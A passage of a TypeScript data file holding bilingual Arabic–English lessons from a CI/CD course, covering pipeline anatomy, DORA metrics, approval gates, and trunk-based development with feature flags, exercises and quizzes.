import type { CourseLesson } from "@/data/course-types";

export const cicdUnit1Part1Lessons: CourseLesson[] = [
  {
    slug: "cicd-mental-model",
    titleAr:
      "النموذج الذهني (Mental Model): التكامل والتسليم والنشر المستمر (CI/CD) من أول دفعة (Push) إلى الإنتاج",
    titleEn:
      "The CI/CD mental model: continuous integration, delivery, and deployment from first push to production",
    summaryAr:
      "مدخل كورس التكامل والنشر المستمران في مجال DevOps والموثوقية، يبني على Git وGitHub ويمهّد للحاويات وKubernetes وTerraform. الفكرة واحدة: كل تغيير صغير يمر بخط أنابيب (Pipeline) آلي يبنيه ويختبره ويجهّزه للنشر، بدل دمج ضخم مؤلم كل شهر ونشر يدوي مرعب كل ربع سنة. نرافق تطبيق متجر (sanad-store) طوال الكورس من أول دفعة حتى نشر آمن قابل للتراجع.",
    summaryEn:
      "Entry to Continuous Integration and Delivery in the DevOps and reliability domain, building on Git and GitHub and paving the way for Docker, Kubernetes, and Terraform. One idea: every small change passes through an automated pipeline that builds, tests, and prepares it for release, instead of a painful giant merge every month and a terrifying manual release every quarter. We follow a store app (sanad-store) throughout, from first push to a safe, reversible deployment.",
    duration: "55 دقيقة",
    source: "https://martinfowler.com/articles/continuousIntegration.html",
    prerequisitesAr: [
      "موضع الكورس: مجال DevOps والموثوقية؛ المتطلب Git وGitHub (فروع وطلبات دمج)، ويمهّد لـDocker وKubernetes وTerraform وهندسة موثوقية المواقع.",
      "يكفي أن تعرف لغة برمجة واحدة وسطر أوامر أساسي؛ أمثلتنا تطبيق ويب بـTypeScript لكن المبادئ تنتقل لأي مكدّس.",
      "سنستخدم GitHub Actions أداةً رئيسية لأنها تعيش بجانب الكود، ونقارن المفاهيم بـGitLab CI وJenkins عند الحاجة.",
    ],
    prerequisitesEn: [
      "Course placement: DevOps and reliability domain; prerequisite Git and GitHub (branches and pull requests), paving the way for Docker, Kubernetes, Terraform, and SRE.",
      "One programming language and basic command line suffice; examples use a TypeScript web app, but the principles transfer to any stack.",
      "We use GitHub Actions as the main tool because it lives beside the code, comparing concepts with GitLab CI and Jenkins where useful.",
    ],
    objectivesAr: [
      "التمييز الدقيق بين التكامل المستمر (Continuous Integration) والتسليم المستمر (Continuous Delivery) والنشر المستمر (Continuous Deployment).",
      "تشريح خط الأنابيب (Pipeline): مراحل (Stages) وبوابات (Gates) وأثر (Artifact) واحد يترقّى بين البيئات.",
      "شرح لماذا الدفعات الصغيرة المتكررة أأمن من الإصدارات الضخمة النادرة بمقاييس DORA الأربعة.",
      "قراءة حالة خط أنابيب وتحديد أين توقّف تغيير ولماذا من سجلّاته.",
      "رسم خط أنابيب متجر كامل على ورقة قبل كتابة أي YAML في الدرس التالي.",
    ],
    objectivesEn: [
      "Distinguish precisely continuous integration, continuous delivery, and continuous deployment.",
      "Anatomize a pipeline: stages, gates, and one artifact promoted across environments.",
      "Explain why small frequent batches are safer than rare giant releases using the four DORA metrics.",
      "Read a pipeline run and pinpoint where a change stopped and why from its logs.",
      "Sketch a complete store pipeline on paper before writing any YAML in the next lesson.",
    ],
    explanationAr: [
      "التكامل المستمر (Continuous Integration — CI) ممارسة قبل أن يكون أداة: كل مطوّر يدمج عمله في الجذع الرئيسي (Trunk) مرة يوميًا على الأقل، وكل دمج يشغّل بناءً واختبارات آلية. الهدف قتل «جحيم الدمج» (Integration Hell) الذي يحدث حين يعمل كلٌّ في فرع معزول أسابيع ثم تتصادم التغييرات دفعة واحدة. القاعدة الذهبية: إذا كسر البناءَ تغييرُك فإصلاحه أولويتك القصوى قبل أي عمل جديد، لأن جذعًا مكسورًا يوقف الفريق كله.",
      "التسليم المستمر (Continuous Delivery) يمدّ الخط بعد الاختبار: كل تغيير ناجح يُبنى أثرًا (Artifact) واحدًا غير قابل للتعديل — صورة حاوية أو حزمة — ويُجهَّز للنشر في أي لحظة بقرار بشري واحد. أما النشر المستمر (Continuous Deployment) فيزيل حتى هذا القرار: كل تغيير يجتاز البوابات يصل المستخدمين تلقائيًا. الفرق بينهما ليس تقنيًا بل درجة ثقة: هل بواباتك قوية بما يكفي لتوقّع مكان الإنسان؟",
      "لماذا ينجح هذا؟ لأن حجم الدفعة (Batch Size) هو محرك الخطر: تغيير من عشرين سطرًا يُراجَع في دقائق ويُختبر بدقة ويُتراجع عنه بلا ألم، بينما إصدار من عشرة آلاف سطر يخفي أي تغيير كسر ماذا. أبحاث DORA أظهرت أن الفرق عالية الأداء تنشر مرات أكثر وبزمن توصيل أقصر وبمعدل فشل أقل معًا — السرعة والاستقرار ليسا مقايضة بل يغذّي كلٌّ منهما الآخر حين تصغر الدفعات وتؤتمت البوابات.",
      "خط الأنابيب (Pipeline) سلسلة مراحل مرتبة: بناء (Build) ثم اختبار (Test) ثم تحليل جودة (Quality) ثم تغليف أثر (Package) ثم نشر تجريبي (Staging) ثم إنتاج (Production). كل مرحلة بوابة (Gate): الفشل يوقف التغيير مبكرًا حيث الإصلاح أرخص، والنجاح يمنح ثقة متراكمة. المبدأ الحاكم: ابنِ الأثر مرة واحدة ورقِّه كما هو بين البيئات؛ إعادة البناء لكل بيئة تعني أنك تختبر شيئًا وتنشر شيئًا آخر.",
    ],
    explanationEn: [
      "Continuous integration (CI) is a practice before it is a tool: every developer merges into the trunk at least daily, and every merge triggers an automated build and tests. The goal is killing integration hell, which happens when everyone works in an isolated branch for weeks and changes collide all at once. The golden rule: if your change breaks the build, fixing it is your top priority before any new work, because a broken trunk stops the whole team.",
      "Continuous delivery extends the line past testing: every successful change is built into one immutable artifact—a container image or package—ready to release at any moment with one human decision. Continuous deployment removes even that decision: every change passing the gates reaches users automatically. The difference is not technical but a degree of trust: are your gates strong enough to sign in place of a human?",
      "Why does this work? Because batch size drives risk: a twenty-line change is reviewed in minutes, tested precisely, and reverted painlessly, while a ten-thousand-line release hides which change broke what. DORA research showed high-performing teams deploy more often, with shorter lead times and lower failure rates together—speed and stability are not a trade-off; each feeds the other when batches shrink and gates are automated.",
      "A pipeline is an ordered chain of stages: build, test, quality analysis, package, staging, production. Each stage is a gate: failure stops the change early where fixing is cheapest, success grants accumulated confidence. The governing principle: build the artifact once and promote it unchanged across environments; rebuilding per environment means you test one thing and ship another.",
    ],
    sections: [
      {
        title: {
          ar: "تشريح خط أنابيب المتجر من الدفعة إلى الإنتاج",
          en: "Anatomy of the store pipeline from push to production",
        },
        paragraphs: {
          ar: [
            "تخيّل دفعة (Push) تصلح حساب خصم في متجرنا. يلتقطها حدث (Event) فيبدأ تشغيل (Run): تُثبَّت التبعيات من ملف القفل، يُفحص الأسلوب والأنواع، تعمل اختبارات الوحدة والتكامل، تُبنى صورة الحاوية وتُوسم برقم الالتزام (Commit SHA)، تُنشر إلى بيئة تجريبية (Staging) وتُفحص صحتها، ثم تنتظر موافقة أو تنطلق للإنتاج. كل خطوة مسجّلة بتوقيت ونتيجة، فلا يعود النشر «صندوقًا أسود» عند شخص واحد.",
            "لاحظ ترتيب المراحل من الأرخص والأسرع إلى الأبطأ: فحص الأسلوب ثوانٍ، اختبارات الوحدة دقيقة، اختبارات المتصفح دقائق. هذا «الفشل السريع» (Fail Fast) يعني أن الخطأ التافه لا ينتظر عشر دقائق ليُكتشف. والمراحل المستقلة تعمل بالتوازي: تحليل الأمان واختبارات الوحدة لا يحتاج أحدهما الآخر.",
          ],
          en: [
            "Imagine a push fixing discount calculation in our store. An event catches it and a run starts: dependencies install from the lockfile, lint and types are checked, unit and integration tests run, the container image is built and tagged with the commit SHA, deployed to staging and health-checked, then waits for approval or proceeds to production. Every step is logged with timing and result, so deployment is no longer a black box owned by one person.",
            "Notice stages ordered cheapest and fastest first: lint in seconds, unit tests in a minute, browser tests in minutes. This fail-fast ordering means a trivial error does not wait ten minutes to be discovered. Independent stages run in parallel: security analysis and unit tests do not need each other.",
          ],
        },
        code: {
          language: "yaml",
          snippet:
            "# .github/workflows/ci.yml — نظرة أولى، التفاصيل في الدرس 3\nname: CI\non: [push, pull_request]\njobs:\n  build-test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - uses: actions/setup-node@v4\n        with: { node-version: 22, cache: npm }\n      - run: npm ci\n      - run: npm run lint && npm run type-check\n      - run: npm test\n      - run: npm run build",
          explanation: {
            ar: "أصغر خط أنابيب حقيقي: حدث، وظيفة، خطوات بناء وفحص واختبار.",
            en: "The smallest real pipeline: event, job, build, check, and test steps.",
          },
          expectedOutput: "✓ lint  ✓ type-check  ✓ 128 tests passed  ✓ build",
        },
        table: {
          title: {
            ar: "قرار: أي مستوى أتمتة يناسب فريقك الآن؟",
            en: "Decision: which automation level fits your team now?",
          },
          headers: {
            ar: ["المستوى", "ما يحدث تلقائيًا", "قرار الإنسان", "يناسب عندما"],
            en: ["Level", "What is automatic", "Human decision", "Fits when"],
          },
          rows: [
            {
              cellsAr: [
                "CI فقط",
                "بناء واختبار كل دمج",
                "النشر كله يدوي",
                "بداية الفريق أو اختبارات ضعيفة",
              ],
              cellsEn: [
                "CI only",
                "Build and test every merge",
                "All deployment manual",
                "Team starting out or weak tests",
              ],
            },
            {
              cellsAr: [
                "تسليم مستمر",
                "أثر جاهز + نشر تجريبي",
                "موافقة على الإنتاج",
                "بوابات قوية ومتطلب تدقيق",
              ],
              cellsEn: [
                "Continuous delivery",
                "Ready artifact + staging deploy",
                "Production approval",
                "Strong gates, audit requirements",
              ],
            },
            {
              cellsAr: [
                "نشر مستمر",
                "حتى الإنتاج مع تراجع آلي",
                "لا شيء روتيني",
                "مراقبة ونشر تدريجي ناضجان",
              ],
              cellsEn: [
                "Continuous deployment",
                "Through production with auto-rollback",
                "Nothing routine",
                "Mature observability and progressive rollout",
              ],
            },
            {
              cellsAr: [
                "نشر يدوي نادر",
                "لا شيء",
                "كل شيء",
                "لا يناسب أحدًا؛ هو المشكلة",
              ],
              cellsEn: [
                "Rare manual release",
                "Nothing",
                "Everything",
                "Fits nobody; it is the problem",
              ],
            },
          ],
        },
      },
      {
        title: {
          ar: "مقاييس DORA: كيف تعرف أن خطّك يتحسن فعلًا؟",
          en: "DORA metrics: how do you know your pipeline is really improving?",
        },
        paragraphs: {
          ar: [
            "أربعة مقاييس تلخّص صحة التسليم: تكرار النشر (Deployment Frequency)، زمن التوصيل من الالتزام إلى الإنتاج (Lead Time for Changes)، معدل فشل التغيير (Change Failure Rate)، وزمن استعادة الخدمة (Time to Restore). الفرق النخبوية تنشر عند الطلب مرات يوميًا، بزمن توصيل أقل من ساعة، وفشل أقل من ١٥٪، واستعادة أقل من ساعة.",
            "المقاييس تُقرأ معًا لا منفردة: نشر أسرع بمعدل فشل متصاعد ليس تحسنًا، واستقرار تام بنشر شهري ليس نجاحًا. وسنعود في الدرس ١٧ لقياس خطّك وتحسينه بالأرقام لا بالانطباعات.",
          ],
          en: [
            "Four metrics summarize delivery health: deployment frequency, lead time for changes, change failure rate, and time to restore service. Elite teams deploy on demand multiple times a day, with lead time under an hour, failure under 15%, and restore under an hour.",
            "Read the metrics together, never alone: faster deploys with rising failure is not improvement, and perfect stability with monthly releases is not success. Lesson 17 returns to measuring and improving your pipeline with numbers, not impressions.",
          ],
        },
        code: {
          language: "bash",
          snippet:
            "# قياس تقريبي من سجل Git وحده\n# تكرار النشر: عدد وسوم الإصدار هذا الشهر\ngit tag --list 'v*' --sort=-creatordate | head\n# زمن التوصيل: من أول التزام في الفرع إلى وسم الإصدار\ngit log --oneline v1.4.0..v1.5.0 | wc -l   # حجم الدفعة",
          explanation: {
            ar: "حجم الدفعة بين إصدارين مؤشر خطر مباشر: كلما كبر صعُب عزل الكاسر.",
            en: "Batch size between releases is a direct risk signal: the bigger it is, the harder isolating the breaker.",
          },
          expectedOutput: "v1.5.0  v1.4.2  v1.4.1  v1.4.0\n23",
        },
      },
      {
        title: {
          ar: "من CI إلى النشر المستمر: سلّم الثقة",
          en: "From CI to continuous deployment: the ladder of trust",
        },
        paragraphs: {
          ar: [
            "لا تقفز من نشر يدوي إلى نشر مستمر كامل. السلّم: أولًا CI على كل طلب دمج، ثم بناء أثر واحد وترقيته لبيئة تجريبية تلقائيًا، ثم نشر إنتاج بموافقة بشرية (تسليم مستمر)، ثم إزالة الموافقة عن التغييرات منخفضة الخطر مع نشر تدريجي وتراجع آلي (نشر مستمر). كل درجة تُبنى على بوابات الدرجة السابقة ومراقبتها.",
            "قرار الموافقة البشرية ليس جبنًا: أنظمة مالية وطبية قد تبقى عند التسليم المستمر عمدًا لمتطلبات تدقيق. المهم أن يكون النشر نفسه آليًا ومجرّبًا ومتكررًا حتى لو بقي القرار بشريًا؛ فالنشر النادر اليدوي هو الخطر، لا وجود زر موافقة.",
          ],
          en: [
            "Do not jump from manual releases to full continuous deployment. The ladder: first CI on every pull request, then one artifact promoted to staging automatically, then production with human approval (continuous delivery), then removing approval for low-risk changes with progressive rollout and automatic rollback (continuous deployment). Each rung builds on the previous rung's gates and observability.",
            "Keeping human approval is not cowardice: financial and medical systems may deliberately stay at continuous delivery for audit requirements. What matters is that deployment itself is automated, rehearsed, and frequent even if the decision stays human; the rare manual release is the risk, not the approval button.",
          ],
        },
        code: {
          language: "yaml",
          snippet:
            '# بوابة موافقة بشرية قبل الإنتاج (تسليم مستمر)\njobs:\n  deploy-production:\n    needs: deploy-staging\n    environment:\n      name: production   # حماية البيئة تطلب مراجعًا معتمدًا\n      url: https://store.example.com\n    runs-on: ubuntu-latest\n    steps:\n      - run: ./scripts/deploy.sh "${{ github.sha }}"',
          explanation: {
            ar: "بيئة محمية: الخط يجهّز كل شيء والإنسان يقرر التوقيت فقط.",
            en: "A protected environment: the pipeline prepares everything, the human only decides timing.",
          },
          expectedOutput: "Waiting for review: production environment",
        },
        callout: {
          kind: "tip",
          title: {
            ar: "نصيحة: الأثر الواحد المرقّى",
            en: "Tip: the single promoted artifact",
          },
          body: {
            ar: "إذا سألت «ما الذي يعمل في الإنتاج الآن؟» فالجواب الصحيح رقم التزام واحد أو بصمة صورة واحدة (Digest)، لا «أحدث ما على الفرع». كل دروس الكورس تخدم هذه الجملة.",
            en: "If asked 'what is running in production now?' the correct answer is one commit SHA or one image digest, not 'the latest on the branch'. Every lesson in this course serves that sentence.",
          },
        },
      },
    ],
    pitfalls: [
      {
        kind: "warning",
        title: {
          ar: "خطأ: CI بلا دمج متكرر",
          en: "Mistake: CI without frequent merging",
        },
        body: {
          ar: "تشغيل اختبارات على فروع تعيش شهرًا ليس تكاملًا مستمرًا؛ الأداة تعمل والممارسة غائبة، ويبقى جحيم الدمج كما هو.",
          en: "Running tests on month-old branches is not continuous integration; the tool works but the practice is absent, and integration hell remains.",
        },
      },
      {
        kind: "warning",
        title: {
          ar: "خطأ: إعادة البناء لكل بيئة",
          en: "Mistake: rebuilding for each environment",
        },
        body: {
          ar: "بناء نسخة للتجريبي وأخرى للإنتاج يعني اختبار أثر ونشر آخر بتبعيات قد تختلف؛ ابنِ مرة ورقِّ البصمة نفسها.",
          en: "Building one copy for staging and another for production means testing one artifact and shipping another with possibly different dependencies; build once and promote the same digest.",
        },
      },
      {
        kind: "security",
        title: {
          ar: "خطأ: خط أنابيب بصلاحيات مفرطة",
          en: "Mistake: an over-privileged pipeline",
        },
        body: {
          ar: "خطّك يستطيع النشر للإنتاج وقراءة الأسرار، فهو هدف ثمين؛ أقل امتياز ومراجعة تغييرات الخط نفسه كأي كود إنتاجي منذ اليوم الأول.",
          en: "Your pipeline can deploy to production and read secrets, making it a prime target; least privilege and reviewing pipeline changes like production code from day one.",
        },
      },
    ],
    exercises: [
      {
        title: {
          ar: "تمرين: ارسم خط أنابيب متجرك",
          en: "Exercise: sketch your store pipeline",
        },
        prompt: {
          ar: "ارسم على ورقة أو ملف نصي مراحل خط أنابيب تطبيق تعرفه: من الدفعة إلى الإنتاج، وحدد لكل مرحلة بوابتها (ما الذي يوقف التغيير) ومدتها التقريبية.",
          en: "Sketch on paper or in a text file the pipeline stages for an app you know: from push to production, naming each stage's gate (what stops the change) and approximate duration.",
        },
        requirements: {
          ar: [
            "خمس مراحل على الأقل مرتبة من الأسرع للأبطأ.",
            "تحديد أين يُبنى الأثر الواحد وأين يُرقّى.",
          ],
          en: [
            "At least five stages ordered fastest to slowest.",
            "Mark where the single artifact is built and where it is promoted.",
          ],
        },
        hint: {
          ar: "ابدأ بما يفشل بسرعة: أسلوب وأنواع قبل اختبارات المتصفح.",
          en: "Start with what fails fast: lint and types before browser tests.",
        },
        solution: {
          language: "text",
          code: "push → lint/type-check (30s) → unit tests (1m) → build image:SHA (2m)\n     → integration tests (3m) → deploy staging + smoke (2m)\n     → approval → deploy production (same image digest) → verify",
          explanation: {
            ar: "بوابة كل مرحلة فشلها؛ والأثر يُبنى مرة قبل التجريبي ويُرقّى كما هو.",
            en: "Each stage's gate is its failure; the artifact is built once before staging and promoted unchanged.",
          },
        },
      },
      {
        title: {
          ar: "تمرين: صنّف سيناريوهات التسليم",
          en: "Exercise: classify delivery scenarios",
        },
        prompt: {
          ar: "صنّف كل سيناريو: CI أم تسليم مستمر أم نشر مستمر أم لا شيء؟ (١) اختبارات على كل طلب دمج ونشر يدوي شهري. (٢) كل دمج ناجح يصل المستخدمين خلال ساعة دون تدخل. (٣) أثر جاهز دائمًا وزر موافقة للنشر.",
          en: "Classify each scenario: CI, continuous delivery, continuous deployment, or none? (1) Tests on every PR, manual monthly release. (2) Every successful merge reaches users within an hour untouched. (3) Artifact always ready, approval button to release.",
        },
        requirements: {
          ar: [
            "تبرير كل تصنيف بجملة واحدة.",
            "ذكر ما ينقص السيناريو الأول ليصبح تسليمًا مستمرًا.",
          ],
          en: [
            "Justify each classification in one sentence.",
            "State what scenario one lacks to become continuous delivery.",
          ],
        },
        hint: {
          ar: "اسأل: أين يقف الإنسان في الطريق إلى المستخدم؟",
          en: "Ask: where does the human stand on the path to the user?",
        },
        solution: {
          language: "text",
          code: "1) CI فقط — النشر يدوي نادر.\n2) نشر مستمر — لا قرار بشري روتيني.\n3) تسليم مستمر — جاهزية دائمة وقرار بشري.\nينقص الأول: أثر واحد مرقّى ونشر آلي مجرّب للتجريبي ثم الإنتاج.",
          explanation: {
            ar: "التصنيف يدور على موضع القرار البشري لا على اسم الأداة.",
            en: "Classification turns on where the human decision sits, not the tool's name.",
          },
        },
      },
    ],
    takeawaysAr: [
      "CI ممارسة دمج متكرر وبناء آلي، لا مجرد خادم اختبارات.",
      "التسليم المستمر جاهزية دائمة بقرار بشري؛ النشر المستمر يزيل القرار الروتيني.",
      "صغر الدفعة محرك السرعة والاستقرار معًا كما تظهر مقاييس DORA.",
      "ابنِ الأثر مرة واحدة ورقِّه ببصمته بين البيئات.",
      "رتّب المراحل فشلًا سريعًا: الأرخص والأسرع أولًا.",
    ],
    takeawaysEn: [
      "CI is frequent merging plus automated builds, not merely a test server.",
      "Continuous delivery is always-ready with a human decision; continuous deployment removes the routine decision.",
      "Small batches drive speed and stability together, as DORA metrics show.",
      "Build the artifact once and promote it by digest across environments.",
      "Order stages fail-fast: cheapest and fastest first.",
    ],
    glossary: [
      {
        term: "Pipeline",
        definition: {
          ar: "خط أنابيب: سلسلة مراحل آلية من الدفعة إلى النشر.",
          en: "Automated stage chain from push to deployment.",
        },
      },
      {
        term: "Artifact",
        definition: {
          ar: "أثر: ناتج بناء واحد غير قابل للتعديل يُرقّى بين البيئات.",
          en: "Immutable build output promoted across environments.",
        },
      },
      {
        term: "Gate",
        definition: {
          ar: "بوابة: فحص يجب اجتيازه لمتابعة التغيير.",
          en: "A check a change must pass to proceed.",
        },
      },
      {
        term: "Trunk",
        definition: {
          ar: "الجذع: الفرع الرئيسي الذي يدمج فيه الجميع باستمرار.",
          en: "The main branch everyone merges into continuously.",
        },
      },
      {
        term: "Lead time",
        definition: {
          ar: "زمن التوصيل: من الالتزام حتى يعمل التغيير في الإنتاج.",
          en: "From commit until the change runs in production.",
        },
      },
    ],
    playgroundMode: "readonly",
    code: "# Sanad Academy — CI/CD demo: pipeline anatomy (summary)\n# push → lint/types → unit tests → build artifact:SHA\n#      → integration tests → staging + smoke → approval\n#      → production (same digest) → verify + monitor\n# Rule: build once, promote the same artifact, fail fast.",
    quiz: [
      {
        questionAr:
          "فريق يشغّل اختبارات على فروع تعيش ستة أسابيع ثم يدمجها. ما الحكم الدقيق؟",
        questionEn:
          "A team runs tests on six-week-old branches then merges them. Precise verdict?",
        optionsAr: [
          "ليس تكاملًا مستمرًا؛ غاب الدمج المتكرر في الجذع",
          "تكامل مستمر كامل لأن الاختبارات آلية",
          "نشر مستمر لأن الدمج يحدث أخيرًا",
          "تسليم مستمر بلا بوابات",
        ],
        optionsEn: [
          "Not CI; frequent trunk merging is missing",
          "Full CI because tests are automated",
          "Continuous deployment because merging eventually happens",
          "Continuous delivery without gates",
        ],
        answer: 0,
        explanationAr:
          "CI ممارسة دمج يومي في الجذع مع بناء آلي؛ أتمتة الاختبار وحدها لا تكفي.",
        explanationEn:
          "CI is daily trunk merging with automated builds; test automation alone is not enough.",
      },
      {
        questionAr: "ما الفرق الجوهري بين التسليم المستمر والنشر المستمر؟",
        questionEn:
          "What is the essential difference between continuous delivery and continuous deployment?",
        optionsAr: [
          "التسليم يستخدم حاويات والنشر لا يستخدمها",
          "التسليم يبقي قرارًا بشريًا للنشر، والنشر يزيله روتينيًا",
          "النشر المستمر أبطأ دائمًا",
          "لا فرق؛ اسمان لشيء واحد",
        ],
        optionsEn: [
          "Delivery uses containers, deployment does not",
          "Delivery keeps a human release decision; deployment removes it routinely",
          "Continuous deployment is always slower",
          "No difference; two names for one thing",
        ],
        answer: 1,
        explanationAr:
          "كلاهما أثر جاهز وبوابات؛ الفرق موضع القرار البشري قبل الإنتاج.",
        explanationEn:
          "Both have a ready artifact and gates; the difference is the human decision before production.",
      },
      {
        questionAr:
          "لماذا تُبنى الصورة مرة واحدة وتُرقّى ببصمتها بدل إعادة بنائها للإنتاج؟",
        questionEn:
          "Why build the image once and promote its digest instead of rebuilding for production?",
        optionsAr: [
          "لتوفير مساحة القرص فقط",
          "لأن سجل الحاويات يمنع البناء الثاني",
          "لأن إعادة البناء قد تنتج تبعيات مختلفة فتختبر شيئًا وتنشر آخر",
          "لإخفاء رقم الالتزام",
        ],
        optionsEn: [
          "Only to save disk space",
          "The registry forbids a second build",
          "Rebuilding may produce different dependencies, testing one thing and shipping another",
          "To hide the commit SHA",
        ],
        answer: 2,
        explanationAr:
          "الأثر الواحد غير القابل للتعديل هو ما اجتاز البوابات فعلًا؛ أي إعادة بناء تكسر هذه الضمانة.",
        explanationEn:
          "The single immutable artifact is what actually passed the gates; any rebuild breaks that guarantee.",
      },
      {
        questionAr: "فريق ينشر شهريًا بلا أي فشل منذ سنة. قراءة DORA الصحيحة؟",
        questionEn:
          "A team deploys monthly with zero failures for a year. Correct DORA reading?",
        optionsAr: [
          "أداء نخبوي لأن الفشل صفر",
          "يجب إيقاف الاختبارات لتسريع النشر",
          "الفشل الصفري يثبت أن البوابات زائدة",
          "المقاييس تُقرأ معًا: تكرار منخفض وزمن توصيل طويل رغم الاستقرار",
        ],
        optionsEn: [
          "Elite performance because failure is zero",
          "Stop testing to deploy faster",
          "Zero failure proves gates are unnecessary",
          "Metrics read together: low frequency and long lead time despite stability",
        ],
        answer: 3,
        explanationAr:
          "الاستقرار وحده ليس أداءً؛ الدفعات الشهرية الضخمة تخفي خطرًا مؤجلًا وتطيل زمن التوصيل.",
        explanationEn:
          "Stability alone is not performance; huge monthly batches hide deferred risk and lengthen lead time.",
      },
    ],
  },
  {
    slug: "trunk-based-development",
    titleAr:
      "التطوير على الجذع (Trunk-Based Development): فروع قصيرة وطلبات دمج (Pull Requests) وأعلام ميزات (Feature Flags)",
    titleEn:
      "Trunk-based development: short-lived branches, pull requests, and feature flags",
    summaryAr:
      "خط الأنابيب لا يصلح عادة دمج سيئة. هذا الدرس يبني عادة الفريق التي تجعل CI ممكنًا: فروع تعيش ساعات أو يومًا، طلبات دمج صغيرة قابلة للمراجعة، جذع دائمًا قابل للنشر، وميزات غير مكتملة تختبئ خلف أعلام (Feature Flags) بدل فروع طويلة. مع طابور دمج (Merge Queue) يحمي الجذع من كسر متزامن.",
    summaryEn:
      "A pipeline cannot fix a bad merging habit. This lesson builds the team habit that makes CI possible: branches living hours or a day, small reviewable pull requests, an always-releasable trunk, and unfinished features hiding behind feature flags instead of long branches. Plus a merge queue protecting the trunk from simultaneous breakage.",
    duration: "50 دقيقة",
    source: "https://trunkbaseddevelopment.com/",
    prerequisitesAr: [
      "Git وGitHub: فروع وطلبات دمج وحل تعارضات أساسي.",
      "الدرس السابق: لماذا صغر الدفعة محرك الأمان.",
    ],
    prerequisitesEn: [
      "Git and GitHub: branches, pull requests, and basic conflict resolution.",
      "Previous lesson: why small batches drive safety.",
    ],
    objectivesAr: [
      "مقارنة التطوير على الجذع بتدفقات الفروع الطويلة وGitFlow بمعايير موضوعية.",
      "تقسيم ميزة كبيرة إلى طلبات دمج صغيرة متسلسلة آمنة.",
      "استخدام أعلام الميزات (Feature Flags) لفصل النشر (Deploy) عن الإطلاق (Release).",
      "ضبط حماية فرع (Branch Protection) وطابور دمج (Merge Queue) يحفظان جذعًا أخضر.",
      "قياس عمر الفرع وحجم طلب الدمج وتحسينهما كعادة فريق.",
    ],
    objectivesEn: [
      "Compare trunk-based development with long-branch flows and GitFlow on objective criteria.",
      "Split a large feature into a safe sequence of small pull requests.",
      "Use feature flags to separate deployment from release.",
      "Configure branch protection and a merge queue keeping the trunk green.",
      "Measure branch age and PR size and improve them as a team habit.",
    ],
    explanationAr: [
      "في التطوير على الجذع (Trunk-Based Development) يعمل الجميع على فرع رئيسي واحد، وفروع الميزات إن وجدت تعيش أقل من يوم أو يومين وتُدمج صغيرة ومتكررة. البديل التاريخي — فروع إصدار وميزات طويلة كما في GitFlow — صُمم لعصر إصدارات مجدولة وبرمجيات تُسلَّم على أقراص؛ ثمنه دمج مؤلم وتأخر اكتشاف التعارضات أسابيع. أبحاث DORA وجدت التطوير على الجذع من أقوى متنبئات أداء التسليم.",
      "طلب الدمج (Pull Request) وحدة المراجعة والبوابة: صغيرًا (أقل من ٤٠٠ سطر تغيير فعلي كقاعدة إرشادية) يُراجَع بتركيز خلال ساعات، وضخمًا يُختم بختم «يبدو جيدًا» دون قراءة. تقسيم الميزة الكبيرة فن: أولًا هيكل وواجهات خلف علم مغلق، ثم منطق باختباراته، ثم واجهة، ثم تفعيل العلم تدريجيًا — كل خطوة آمنة وحدها وقابلة للتراجع.",
      "علم الميزة (Feature Flag) شرط تشغيل يقرر إظهار مسار كود جديد دون نشر جديد. به ينفصل النشر (Deploy: الكود وصل الإنتاج) عن الإطلاق (Release: المستخدمون يرونه): تنشر كودًا نائمًا، تفعّله لفريقك، ثم ٥٪ من المستخدمين، ثم الجميع، وتطفئه فورًا عند مشكلة دون تراجع نشر. الثمن ديون أعلام قديمة يجب حذفها بعد الإطلاق الكامل، وإلا تحولت الشيفرة لمتاهة شروط.",
      "حماية الفرع (Branch Protection) تجعل القواعد آلية لا وعودًا: لا دفع مباشر للجذع، فحوص مطلوبة ناجحة، مراجعة واحدة على الأقل، وفرع محدّث قبل الدمج. وطابور الدمج (Merge Queue) يحل سباق «كل طلب أخضر وحده لكن دمجهما يكسر الجذع»: يدمج الطلبات تباعًا في نسخة مؤقتة ويختبر النتيجة المجمعة قبل إدخالها الجذع فعليًا.",
    ],
    explanationEn: [
      "In trunk-based development everyone works on one main branch, and feature branches, if any, live less than a day or two and merge small and often. The historical alternative—long release and feature branches as in GitFlow—was designed for scheduled releases and software shipped on disks; its price is painful merging and conflicts discovered weeks late. DORA research found trunk-based development among the strongest predictors of delivery performance.",
      "The pull request is the unit of review and gating: small (under ~400 changed lines as a guideline) it gets focused review within hours; huge, it gets rubber-stamped unread. Splitting a big feature is a craft: first skeleton and interfaces behind a closed flag, then logic with its tests, then UI, then gradual flag enablement—each step safe alone and reversible.",
      "A feature flag is a runtime condition deciding whether a new code path shows, without a new deployment. It separates deploy (code reached production) from release (users see it): ship dormant code, enable for your team, then 5% of users, then everyone, and switch it off instantly on trouble without a rollback. The price is stale-flag debt that must be deleted after full rollout, or the code becomes a maze of conditions.",
      "Branch protection makes rules automated, not promises: no direct trunk pushes, required checks passing, at least one review, branch up to date before merging. A merge queue solves the race where each PR is green alone but merging both breaks the trunk: it merges PRs sequentially into a temporary result and tests the combination before landing it on the trunk.",
    ],
    sections: [
      {
        title: {
          ar: "تقسيم ميزة كبيرة: خصومات المتجر في أربعة طلبات",
          en: "Splitting a big feature: store discounts in four PRs",
        },
        paragraphs: {
          ar: [
            "ميزة «كوبونات خصم» كاملة قد تكون ٢٠٠٠ سطر. مقسمة: (١) جدول الكوبونات ونموذج البيانات مع ترحيل آمن، (٢) خدمة حساب الخصم باختبارات وحدة شاملة خلف علم مغلق، (٣) واجهة إدخال الكوبون تظهر بالعلم فقط، (٤) تفعيل تدريجي ومراقبة ثم حذف العلم والمسار القديم. كل طلب يُراجَع ويُدمج ويُنشر وحده دون أن يرى المستخدم شيئًا ناقصًا.",
            "القاعدة: كل طلب دمج يترك الجذع قابلًا للنشر. إن لم تستطع تقسيم تغيير دون كسر الجذع مؤقتًا، فغالبًا تحتاج علم ميزة أو طبقة توافق (Compatibility Shim) لا فرعًا أطول.",
          ],
          en: [
            "A complete 'discount coupons' feature might be 2,000 lines. Split: (1) coupons table and data model with a safe migration, (2) discount calculation service with thorough unit tests behind a closed flag, (3) coupon entry UI shown only by the flag, (4) gradual enablement, monitoring, then deleting the flag and old path. Each PR is reviewed, merged, and deployed alone without users seeing anything unfinished.",
            "The rule: every PR leaves the trunk releasable. If you cannot split a change without temporarily breaking the trunk, you usually need a feature flag or a compatibility shim, not a longer branch.",
          ],
        },
        code: {
          language: "bash",
          snippet:
